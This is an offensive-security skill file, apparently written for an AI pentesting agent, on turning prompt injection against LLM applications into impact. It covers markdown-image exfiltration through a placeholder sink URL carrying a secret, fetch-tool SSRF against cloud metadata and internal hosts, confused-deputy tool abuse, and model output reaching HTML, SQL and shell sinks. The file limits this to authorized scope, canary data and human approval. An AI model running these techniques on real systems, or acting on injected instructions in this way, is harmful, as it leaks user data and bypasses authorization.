---
name: ai-exfil-and-tool-abuse
description: Turn a prompt-injection foothold into real impact — data exfiltration via auto-rendered markdown images/links, browse/fetch-tool SSRF (cloud metadata, internal hosts), abuse of DB/search/email/state-changing tools, and LLM output consumed downstream as HTML/SQL/shell/code. Use after ai-recon/ai-prompt-injection reach a boundary; delegates the downstream sink to the owning family.
---
# AI Exfil & Tool Abuse — foothold → impact

Read `offsec-family-llm-security/SKILL.md` and `offsec-llm-security-hub/SKILL.md` first. This skill
converts an injection/agency foothold into an **observed unauthorized action/access**. Most impact here
crosses into another family's sink — **delegate the sink, keep the LLM root-cause**.

## Scope gate
Only authorized assets/identities/test accounts. Exfil canaries must egress only to **your controlled
sink inside authorized scope** (or an out-of-band host the program permits). Internal/metadata hosts
reached via a tool are third-party assets → confirm the program authorizes them before pushing; otherwise
record in `scope_requests`/`human_steps`. No destructive or state-changing action without human approval.

## Attack classes

### 1. Markdown / image / link exfil (data egress via rendering)
If `ai-recon` B4 showed the client auto-renders Markdown images/links: an injection can make the model
emit `![x](https://YOUR-SINK/?q=<secret>)` so the **client fetches your URL with secret data in the query**
— zero user click. Proof = a request arriving at your sink carrying the canary. Variants: clickable links
(needs a click), reference-style links, image beacons, DNS-only exfil. Keep the exfiltrated value a
**canary**, never real data.

### 2. Browse / fetch-tool SSRF → **delegate `request-forgery`**
If the model has a browse/fetch/url tool, test whether it will fetch attacker-chosen internal URLs:
cloud metadata (`169.254.169.254`, GCP/Azure IMDS), `localhost`/internal hostnames, `file://`. The LLM is
the SSRF *delivery*; the SSRF *finding* belongs to `request-forgery` (and cloud metadata to `infra`).
Record the root cause (model fetched an unauthorized host via injection) and delegate.

### 3. Tool / data abuse (excessive agency, confused deputy)
- **DB/search tools:** does the model run attacker-controlled queries, or read rows beyond the test
  identity's authorization? Cross-tenant/-user reads → `retrieval-disclosure` or delegate `access-auth`;
  SQL/NoSQL injection through a tool → delegate `injection`.
- **Email/message/calendar/file/commit tools:** state-changing actions triggered by injected content
  (send, delete, share, push) = confused-deputy. **Human-gated** — describe the exact action in
  `human_steps`; do not execute a destructive/irreversible action to "prove" it.
- **Permission boundary:** a tool callable beyond the granted test role = excessive agency.

### 4. LLM output consumed downstream → **delegate the sink family**
Where does model output go? Rendered as HTML → stored/reflected **XSS** (`client-side`); into SQL →
**SQLi** (`injection`); into a shell/command → **command injection** (`injection`); into a template →
**SSTI** (`injection`); into CSV/a config → the matching class. The LLM is the injection *source*; prove
the sink executes it, then delegate with the root cause noted.

## Checklist (per attack)
- [ ] E1 Rendering/tool/data surface taken from `ai-recon`
- [ ] E2 Exfil: canary egress to controlled sink observed at the sink (request log) — not just model text
- [ ] E3 SSRF: unauthorized host fetch observed via gateway-observable aftermath; delegated `request-forgery`/`infra`
- [ ] E4 Tool abuse: unauthorized/out-of-role tool call observed at the executor; destructive actions in `human_steps`
- [ ] E5 Downstream sink: execution confirmed at the sink; delegated to the owning family
- [ ] E6 Retested ≥5×; chained via `offsec-shared-exploit-chaining` (observed/hypothetical/blocked)

## Classification / severity hints
| Observed | Classification | Hint |
|---|---|---|
| Canary exfiltrated to your sink with no user interaction | `data-exfiltration` | high–critical |
| Browse tool fetches cloud metadata / internal host | SSRF (delegate) | high–critical |
| Injected content triggers a state-changing tool action | `excessive-agency` / confused-deputy | high–critical |
| Model output executes at an HTML/SQL/shell sink | downstream injection (delegate) | per sink |
| Cross-tenant/-user data read via a tool | `retrieval-disclosure` / delegate `access-auth` | high–critical |

## False-positive guards
- Model *claiming* it sent/fetched/exfiltrated is not proof — require the observation at the sink/executor.
- An image/link the client shows but does **not** fetch is not exfil — confirm the outbound request.
- A refusal or a benign answer = `not_reproduced`/`inconclusive`.
- Exfil of *your own* test data proves the mechanism; never exfiltrate real user/tenant data to show impact.

Source ideas: `T3MP3ST` (tool-call boundary, evidence gate), `ST3GG` (network covert channels — exfil side).
